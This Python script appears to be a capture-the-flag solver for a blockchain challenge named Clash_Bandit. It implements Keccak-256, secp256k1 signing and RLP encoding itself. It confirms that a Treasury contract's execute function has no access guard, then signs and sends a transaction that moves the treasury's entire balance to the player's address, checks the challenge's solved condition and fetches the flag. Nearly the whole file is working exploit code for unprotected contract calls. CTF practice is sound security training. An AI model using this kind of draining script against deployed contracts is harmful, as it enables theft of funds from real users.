import hashlib
import hmac
import json
import os
import pathlib
import re
import sys
import time
import urllib.request

ROTATION_OFFSETS = [
    [0, 36, 3, 41, 18],
    [1, 44, 10, 45, 2],
    [62, 6, 43, 15, 61],
    [28, 55, 25, 21, 56],
    [27, 20, 39, 8, 14],
]

ROUND_CONSTANTS = [
    0x0000000000000001, 0x0000000000008082, 0x800000000000808A, 0x8000000080008000,
    0x000000000000808B, 0x0000000080000001, 0x8000000080008081, 0x8000000000008009,
    0x000000000000008A, 0x0000000000000088, 0x0000000080008009, 0x000000008000000A,
    0x000000008000808B, 0x800000000000008B, 0x8000000000008089, 0x8000000000008003,
    0x8000000000008002, 0x8000000000000080, 0x000000000000800A, 0x800000008000000A,
    0x8000000080008081, 0x8000000000008080, 0x0000000080000001, 0x8000000080008008,
]

MASK64 = 0xFFFFFFFFFFFFFFFF
P_SECP = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
N_SECP = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G_SECP = (
    0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
    0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8,
)


def rol64(x, n):
    n %= 64
    return ((x << n) | (x >> (64 - n))) & MASK64


def keccak_f1600(state):
    for rc in ROUND_CONSTANTS:
        c = [state[x][0] ^ state[x][1] ^ state[x][2] ^ state[x][3] ^ state[x][4] for x in range(5)]
        d = [c[(x - 1) % 5] ^ rol64(c[(x + 1) % 5], 1) for x in range(5)]
        for x in range(5):
            for y in range(5):
                state[x][y] ^= d[x]
        b = [[0] * 5 for _ in range(5)]
        for x in range(5):
            for y in range(5):
                b[y][(2 * x + 3 * y) % 5] = rol64(state[x][y], ROTATION_OFFSETS[x][y])
        for x in range(5):
            for y in range(5):
                state[x][y] = b[x][y] ^ ((~b[(x + 1) % 5][y]) & b[(x + 2) % 5][y])
        state[0][0] ^= rc


def keccak256(data):
    rate = 136
    padded = bytearray(data)
    padded.append(0x01)
    while len(padded) % rate != 0:
        padded.append(0x00)
    padded[-1] |= 0x80
    state = [[0] * 5 for _ in range(5)]
    for offset in range(0, len(padded), rate):
        block = padded[offset : offset + rate]
        for i in range(rate // 8):
            lane = int.from_bytes(block[8 * i : 8 * (i + 1)], "little")
            state[i % 5][i // 5] ^= lane
        keccak_f1600(state)
    out = bytearray()
    for i in range(4):
        out.extend(state[i % 5][i // 5].to_bytes(8, "little"))
    return bytes(out)


def point_add(p1, p2):
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2 and (y1 + y2) % P_SECP == 0:
        return None
    if p1 == p2:
        lam = (3 * x1 * x1) * pow(2 * y1, -1, P_SECP) % P_SECP
    else:
        lam = (y2 - y1) * pow(x2 - x1, -1, P_SECP) % P_SECP
    x3 = (lam * lam - x1 - x2) % P_SECP
    y3 = (lam * (x1 - x3) - y1) % P_SECP
    return (x3, y3)


def scalar_mul(k, pt=G_SECP):
    res = None
    addend = pt
    while k:
        if k & 1:
            res = point_add(res, addend)
        addend = point_add(addend, addend)
        k >>= 1
    return res


def privkey_to_address(priv_int):
    x, y = scalar_mul(priv_int)
    pub = x.to_bytes(32, "big") + y.to_bytes(32, "big")
    return "0x" + keccak256(pub)[-20:].hex()


def ecrecover_digest(digest32, rec_id, r, s):
    if not (1 <= r < N_SECP and 1 <= s < N_SECP):
        raise ValueError("invalid signature scalar")
    x = r + (rec_id // 2) * N_SECP
    if x >= P_SECP:
        raise ValueError("x out of field range")
    alpha = (pow(x, 3, P_SECP) + 7) % P_SECP
    y = pow(alpha, (P_SECP + 1) // 4, P_SECP)
    if (y * y) % P_SECP != alpha:
        raise ValueError("point not on curve")
    if (y & 1) != (rec_id & 1):
        y = P_SECP - y
    r_pt = (x, y)
    z = int.from_bytes(digest32, "big")
    r_inv = pow(r, -1, N_SECP)
    u1 = (-z * r_inv) % N_SECP
    u2 = (s * r_inv) % N_SECP
    q_pt = point_add(scalar_mul(u1, G_SECP), scalar_mul(u2, r_pt))
    if q_pt is None:
        raise ValueError("point at infinity recovered")
    pub = q_pt[0].to_bytes(32, "big") + q_pt[1].to_bytes(32, "big")
    return "0x" + keccak256(pub)[-20:].hex()


def rlp_int_bytes(val):
    if val == 0:
        return b""
    length = (val.bit_length() + 7) // 8
    return val.to_bytes(length, "big")


def rlp_encode(item):
    if isinstance(item, int):
        return rlp_encode(rlp_int_bytes(item))
    if isinstance(item, (bytes, bytearray)):
        data = bytes(item)
        if len(data) == 1 and data[0] < 0x80:
            return data
        if len(data) <= 55:
            return bytes([0x80 + len(data)]) + data
        len_bytes = rlp_int_bytes(len(data))
        return bytes([0xB7 + len(len_bytes)]) + len_bytes + data
    if isinstance(item, (list, tuple)):
        payload = b"".join(rlp_encode(sub) for sub in item)
        if len(payload) <= 55:
            return bytes([0xC0 + len(payload)]) + payload
        len_bytes = rlp_int_bytes(len(payload))
        return bytes([0xF7 + len(len_bytes)]) + len_bytes + payload
    raise TypeError(type(item))


def rfc6979_k(priv_int, digest32):
    x_bytes = priv_int.to_bytes(32, "big")
    v = b"\x01" * 32
    k = b"\x00" * 32
    k = hmac.new(k, v + b"\x00" + x_bytes + digest32, hashlib.sha256).digest()
    v = hmac.new(k, v, hashlib.sha256).digest()
    k = hmac.new(k, v + b"\x01" + x_bytes + digest32, hashlib.sha256).digest()
    v = hmac.new(k, v, hashlib.sha256).digest()
    while True:
        t = b""
        while len(t) < 32:
            v = hmac.new(k, v, hashlib.sha256).digest()
            t += v
        cand = int.from_bytes(t[:32], "big")
        if 1 <= cand < N_SECP:
            return cand
        k = hmac.new(k, v + b"\x00", hashlib.sha256).digest()
        v = hmac.new(k, v, hashlib.sha256).digest()


def sign_digest(priv_int, digest32):
    z = int.from_bytes(digest32, "big")
    k = rfc6979_k(priv_int, digest32)
    rx, ry = scalar_mul(k)
    r = rx % N_SECP
    s = (pow(k, -1, N_SECP) * (z + r * priv_int)) % N_SECP
    rec_id = ry & 1
    if s > N_SECP // 2:
        s = N_SECP - s
        rec_id ^= 1
    return rec_id, r, s


def build_signed_legacy_tx(priv_int, nonce, gas_price, gas_limit, to_hex, value, data, chain_id):
    to_bytes = bytes.fromhex(to_hex.lower().removeprefix("0x"))
    if chain_id > 0:
        raw = [nonce, gas_price, gas_limit, to_bytes, value, data, chain_id, 0, 0]
    else:
        raw = [nonce, gas_price, gas_limit, to_bytes, value, data]
    digest = keccak256(rlp_encode(raw))
    rec_id, r, s = sign_digest(priv_int, digest)
    if chain_id > 0:
        v = chain_id * 2 + 35 + rec_id
    else:
        v = 27 + rec_id
    signed = [nonce, gas_price, gas_limit, to_bytes, value, data, v, r, s]
    return "0x" + rlp_encode(signed).hex(), digest, rec_id, r, s


def rpc_call(rpc_url, method, params):
    payload = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    req = urllib.request.Request(rpc_url, data=payload, headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=15) as resp:
        data = json.loads(resp.read().decode())
    if "error" in data and data["error"] is not None:
        raise RuntimeError(str(data["error"]))
    return data["result"]


def has_challenge_sources(path):
    return (path / "src" / "Treasury.sol").is_file() and (path / "src" / "Setup.sol").is_file()


def locate_challenge_dir():
    env_dir = os.environ.get("CTF_CHALLENGE_DIR")
    if env_dir:
        base = pathlib.Path(env_dir)
        for cand in (base, base / "challenge"):
            if has_challenge_sources(cand):
                return cand
        raise FileNotFoundError(f"CTF_CHALLENGE_DIR missing src/Treasury.sol or src/Setup.sol: {env_dir}")

    candidates = [
        pathlib.Path.cwd(),
        pathlib.Path.cwd() / "challenge",
        pathlib.Path(__file__).resolve().parent,
        pathlib.Path(__file__).resolve().parent / "challenge",
        pathlib.Path("/home/light/Workspace/CTF/bi0sctf-2026/blockchain/Clash_Bandit/challenge"),
    ]
    for cand in candidates:
        if has_challenge_sources(cand):
            return cand
    raise FileNotFoundError("challenge directory with src/Treasury.sol and src/Setup.sol not found")


def strip_solidity_comments(source):
    out = []
    i = 0
    n = len(source)
    while i < n:
        if source[i] == '"':
            out.append(source[i])
            i += 1
            while i < n:
                ch = source[i]
                out.append(ch)
                i += 1
                if ch == "\\" and i < n:
                    out.append(source[i])
                    i += 1
                elif ch == '"':
                    break
        elif source[i : i + 2] == "//":
            i += 2
            while i < n and source[i] != "\n":
                i += 1
        elif source[i : i + 2] == "/*":
            i += 2
            while i + 1 < n and source[i : i + 2] != "*/":
                i += 1
            i += 2
        else:
            out.append(source[i])
            i += 1
    return "".join(out)


def extract_function_body(source, func_sig_prefix):
    idx = source.index(func_sig_prefix)
    brace_start = source.index("{", idx)
    depth = 0
    for pos in range(brace_start, len(source)):
        if source[pos] == "{":
            depth += 1
        elif source[pos] == "}":
            depth -= 1
            if depth == 0:
                return source[idx : pos + 1]
    raise ValueError("unclosed function body")


def build_execute_calldata(target_addr, value_wei, inner_data):
    addr_bytes = bytes.fromhex(target_addr.lower().removeprefix("0x"))
    if len(addr_bytes) != 20:
        raise ValueError("invalid address byte length")
    pad_len = (32 - (len(inner_data) % 32)) % 32
    exec_calldata = (
        addr_bytes.rjust(32, b"\x00")
        + value_wei.to_bytes(32, "big")
        + (96).to_bytes(32, "big")
        + len(inner_data).to_bytes(32, "big")
        + inner_data
        + b"\x00" * pad_len
    )
    selector = keccak256(b"execute(bytes32,bytes)")[:4]
    outer_pad = (32 - (len(exec_calldata) % 32)) % 32
    return (
        selector
        + b"\x00" * 32
        + (64).to_bytes(32, "big")
        + len(exec_calldata).to_bytes(32, "big")
        + exec_calldata
        + b"\x00" * outer_pad
    )


def decode_execute_calldata(full_calldata):
    selector = full_calldata[:4]
    if selector != keccak256(b"execute(bytes32,bytes)")[:4]:
        raise ValueError("selector mismatch")
    args = full_calldata[4:]
    mode = args[0:32]
    offset = int.from_bytes(args[32:64], "big")
    exec_len = int.from_bytes(args[offset : offset + 32], "big")
    exec_bytes = args[offset + 32 : offset + 32 + exec_len]
    target = "0x" + exec_bytes[12:32].hex()
    value = int.from_bytes(exec_bytes[32:64], "big")
    data_offset = int.from_bytes(exec_bytes[64:96], "big")
    data_len = int.from_bytes(exec_bytes[data_offset : data_offset + 32], "big")
    data = exec_bytes[data_offset + 32 : data_offset + 32 + data_len]
    return mode, target, value, data


def verify_contracts_and_build_params(challenge_dir):
    if keccak256(b"").hex() != "c5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470":
        raise RuntimeError("keccak256 self-test failed")
    if keccak256(b"execute(bytes32,bytes)")[:4].hex() != "e9ae5c53":
        raise RuntimeError("execute selector mismatch")

    deploy_path = challenge_dir / "script" / "Deploy.s.sol"
    setup_src = strip_solidity_comments((challenge_dir / "src" / "Setup.sol").read_text())
    treasury_src = strip_solidity_comments((challenge_dir / "src" / "Treasury.sol").read_text())

    funding_match = re.search(r"INITIAL_FUNDING\s*=\s*(\d+)\s+ether\s*;", setup_src)
    if not funding_match:
        raise RuntimeError("failed to parse INITIAL_FUNDING from Setup.sol")
    funding_wei = int(funding_match.group(1)) * 10**18

    is_solved_fn = extract_function_body(setup_src, "function isSolved(")
    threshold_match = re.search(r"player\.balance\s*>\s*(\d+)\s+ether", is_solved_fn)
    if not threshold_match:
        raise RuntimeError("Setup.isSolved() invariant not matched")
    threshold_wei = int(threshold_match.group(1)) * 10**18

    setup_ctor = extract_function_body(setup_src, "constructor(")
    if "INITIAL_FUNDING" not in setup_ctor or "treasury" not in setup_ctor:
        raise RuntimeError("Setup constructor does not fund treasury")

    if deploy_path.is_file():
        deploy_src = strip_solidity_comments(deploy_path.read_text())
        player_match = re.search(r"address\s+player\s*=\s*(0x[0-9a-fA-F]{40})\s*;", deploy_src)
        pk_match = re.search(r"bytes32\s+playerPK\s*=\s*(0x[0-9a-fA-F]{64})\s*;", deploy_src)
        if not player_match or not pk_match:
            raise RuntimeError("failed to parse player parameters from Deploy.s.sol")
        player_addr = player_match.group(1)
        default_pk = pk_match.group(1)
    else:
        player_addr = os.environ.get("PLAYER_ADDR", "")
        default_pk = (
            os.environ.get("PLAYER_PK")
            or os.environ.get("PRIVATE_KEY")
            or os.environ.get("ETH_PRIVATE_KEY")
            or os.environ.get("CTF_PRIVATE_KEY")
            or os.environ.get("PLAYER_PRIVATE_KEY")
            or ""
        )
        if not default_pk:
            raise RuntimeError("Deploy.s.sol missing and signing private key not set")
        if not player_addr:
            player_addr = privkey_to_address(int(default_pk, 16))

    env_pk = (
        os.environ.get("PLAYER_PK")
        or os.environ.get("PRIVATE_KEY")
        or os.environ.get("ETH_PRIVATE_KEY")
        or os.environ.get("CTF_PRIVATE_KEY")
        or os.environ.get("PLAYER_PRIVATE_KEY")
    )
    signer_pk_int = int(env_pk or default_pk, 16)
    signer_addr = privkey_to_address(signer_pk_int)
    if not env_pk and signer_addr.lower() != player_addr.lower():
        raise RuntimeError("derived address mismatch")
    target_player = os.environ.get("PLAYER_ADDR") or player_addr

    if re.search(r"bool\s+(?:public\s+|internal\s+|private\s+)?_locked\s*=\s*true", treasury_src):
        raise RuntimeError("Treasury._locked unexpectedly initialized to true")
    treasury_ctor = extract_function_body(treasury_src, "constructor(")
    if "_locked" in treasury_ctor and "true" in treasury_ctor:
        raise RuntimeError("Treasury constructor unexpectedly locks contract")

    execute_fn = extract_function_body(treasury_src, "function execute(")
    forbidden_guards = (
        "msg.sender",
        "tx.origin",
        "owner",
        "executeWhitelist",
        "installedModules",
        "isModuleInstalled",
        "whitelisted",
        "NotOwner",
        "NotExecutor",
        "TargetNotAllowed",
    )
    for token in forbidden_guards:
        if token in execute_fn:
            raise RuntimeError(f"Treasury.execute unexpectedly enforces {token}")
    if not re.search(r"target\.call\s*\{\s*value\s*:\s*value\s*\}\s*\(\s*data\s*\)", execute_fn):
        raise RuntimeError("Treasury.execute missing target.call{value: value}(data)")

    return {
        "target_player": target_player,
        "signer_addr": signer_addr,
        "player_pk_int": signer_pk_int,
        "funding_wei": funding_wei,
        "threshold_wei": threshold_wei,
    }


def simulate_offline_exploit(params):
    target_player = params["target_player"]
    signer_addr = params["signer_addr"]
    player_pk_int = params["player_pk_int"]
    funding_wei = params["funding_wei"]
    threshold_wei = params["threshold_wei"]

    calldata = build_execute_calldata(target_player, funding_wei, b"")
    mode, dec_target, dec_value, dec_data = decode_execute_calldata(calldata)
    if (
        mode != b"\x00" * 32
        or dec_target.lower() != target_player.lower()
        or dec_value != funding_wei
        or dec_data != b""
    ):
        raise RuntimeError("execute calldata round-trip mismatch")

    sim_treasury_addr = "0x" + keccak256(b"Treasury")[-20:].hex()
    raw_tx, digest, rec_id, r, s = build_signed_legacy_tx(
        player_pk_int, 0, 10**9, 200000, sim_treasury_addr, 0, calldata, 31337
    )
    recovered = ecrecover_digest(digest, rec_id, r, s)
    if recovered.lower() != signer_addr.lower():
        raise RuntimeError("signed transaction ecrecover mismatch")

    treasury_balance = funding_wei
    player_initial_wei = int(os.environ.get("PLAYER_INITIAL_WEI", str(10**18)))
    gas_cost_wei = 50000 * 10**9
    if player_initial_wei <= gas_cost_wei:
        raise RuntimeError("player initial balance insufficient for gas")
    if dec_target == "0x0000000000000000000000000000000000000000":
        raise RuntimeError("zero target address")
    if treasury_balance < dec_value:
        raise RuntimeError("insufficient treasury balance")

    treasury_balance_after = treasury_balance - dec_value
    player_balance_after = player_initial_wei + dec_value - gas_cost_wei
    solved = player_balance_after > threshold_wei
    if not solved:
        raise RuntimeError("offline invariant check did not satisfy Setup.isSolved()")

    return {
        "mode": "offline_verified",
        "target_player": target_player,
        "funding_wei": str(funding_wei),
        "threshold_wei": str(threshold_wei),
        "calldata_len": len(calldata),
        "treasury_execute_calldata": "0x" + calldata.hex(),
        "sample_signed_tx": raw_tx,
        "recovered_signer": recovered,
        "treasury_balance_after_wei": str(treasury_balance_after),
        "player_balance_after_wei": str(player_balance_after),
        "is_solved": solved,
    }


def resolve_live_endpoints():
    rpc_url = (
        os.environ.get("RPC_URL")
        or os.environ.get("ETH_RPC_URL")
        or os.environ.get("CTF_RPC_URL")
        or os.environ.get("CTF_TARGET_URL")
    )
    if not rpc_url:
        host = os.environ.get("CTF_HOST")
        port = os.environ.get("CTF_PORT")
        if host and port:
            rpc_url = f"http://{host}:{port}"

    setup_addr = (
        os.environ.get("SETUP_ADDR")
        or os.environ.get("SETUP_ADDRESS")
        or os.environ.get("CTF_SETUP_ADDR")
        or os.environ.get("TARGET_ADDR")
    )
    flag_url = os.environ.get("FLAG_URL") or os.environ.get("CTF_FLAG_URL")
    json_pk = None

    if rpc_url and not setup_addr:
        try:
            with urllib.request.urlopen(rpc_url, timeout=5) as resp:
                body = resp.read().decode()
            info = json.loads(body)
            if isinstance(info, dict):
                rpc_url = info.get("rpc_url") or info.get("rpc") or rpc_url
                setup_addr = info.get("setup_address") or info.get("setup") or info.get("contract")
                flag_url = flag_url or info.get("flag_url")
                json_pk = info.get("private_key") or info.get("player_pk") or info.get("player_private_key")
        except Exception:
            pass

    return rpc_url, setup_addr, flag_url, json_pk


def wait_for_receipt(rpc_url, tx_hash, timeout_secs=20):
    deadline = time.time() + timeout_secs
    while time.time() < deadline:
        receipt = rpc_call(rpc_url, "eth_getTransactionReceipt", [tx_hash])
        if receipt is not None:
            return receipt
        time.sleep(0.3)
    raise RuntimeError(f"timed out waiting for tx receipt {tx_hash}")


def main():
    challenge_dir = locate_challenge_dir()
    params = verify_contracts_and_build_params(challenge_dir)
    offline_summary = simulate_offline_exploit(params)

    rpc_url, setup_addr, flag_url, json_pk = resolve_live_endpoints()
    if not rpc_url or not setup_addr:
        print(json.dumps(offline_summary))
        return

    signer_pk_int = int(json_pk, 16) if json_pk else params["player_pk_int"]
    signer_addr = privkey_to_address(signer_pk_int)

    player_sel = "0x" + keccak256(b"player()")[:4].hex()
    player_res = rpc_call(rpc_url, "eth_call", [{"to": setup_addr, "data": player_sel}, "latest"])
    live_player = params["target_player"]
    if isinstance(player_res, str) and len(player_res) >= 42:
        cand = "0x" + player_res[-40:]
        if int(cand, 16) != 0:
            live_player = cand

    treasury_sel = "0x" + keccak256(b"treasury()")[:4].hex()
    treasury_res = rpc_call(rpc_url, "eth_call", [{"to": setup_addr, "data": treasury_sel}, "latest"])
    treasury_addr = "0x" + treasury_res[-40:]

    is_solved_sel = "0x" + keccak256(b"isSolved()")[:4].hex()
    already_solved = rpc_call(rpc_url, "eth_call", [{"to": setup_addr, "data": is_solved_sel}, "latest"])
    tx_hash = None
    drain_wei = 0

    if isinstance(already_solved, str) and len(already_solved) > 2 and int(already_solved, 16) == 1:
        pass
    else:
        treasury_bal = int(rpc_call(rpc_url, "eth_getBalance", [treasury_addr, "latest"]), 16)
        drain_wei = treasury_bal if treasury_bal > 0 else params["funding_wei"]
        tx_value = 0
        if signer_addr.lower() != live_player.lower():
            live_player_bal = int(rpc_call(rpc_url, "eth_getBalance", [live_player, "latest"]), 16)
            if live_player_bal + drain_wei <= params["threshold_wei"]:
                tx_value = params["threshold_wei"] + 1 - (live_player_bal + drain_wei)
                drain_wei += tx_value
        calldata = build_execute_calldata(live_player, drain_wei, b"")

        chain_id = int(rpc_call(rpc_url, "eth_chainId", []), 16)
        nonce = int(rpc_call(rpc_url, "eth_getTransactionCount", [signer_addr, "latest"]), 16)
        gas_price = int(rpc_call(rpc_url, "eth_gasPrice", []), 16)
        raw_tx, _, _, _, _ = build_signed_legacy_tx(
            signer_pk_int, nonce, gas_price, 200000, treasury_addr, tx_value, calldata, chain_id
        )
        tx_hash = rpc_call(rpc_url, "eth_sendRawTransaction", [raw_tx])
        receipt = wait_for_receipt(rpc_url, tx_hash)
        if int(receipt.get("status", "0x0"), 16) != 1:
            raise RuntimeError(f"transaction reverted: {tx_hash}")

        solved_res = rpc_call(rpc_url, "eth_call", [{"to": setup_addr, "data": is_solved_sel}, "latest"])
        if int(solved_res, 16) != 1:
            raise RuntimeError(f"Setup.isSolved() returned false after tx {tx_hash}")

    if flag_url:
        with urllib.request.urlopen(flag_url, timeout=15) as resp:
            text = resp.read().decode()
        m = re.search(r"bi0s(?:[Cc][Tt][Ff])?\{[^}]+\}", text)
        if not m:
            raise RuntimeError("flag endpoint response did not contain flag pattern")
        print(m.group(0))
        return

    print(
        json.dumps(
            {
                "mode": "live_rpc",
                "tx_hash": tx_hash,
                "treasury": treasury_addr,
                "target_player": live_player,
                "drain_wei": str(drain_wei),
                "is_solved": True,
            }
        )
    )


if __name__ == "__main__":
    main()
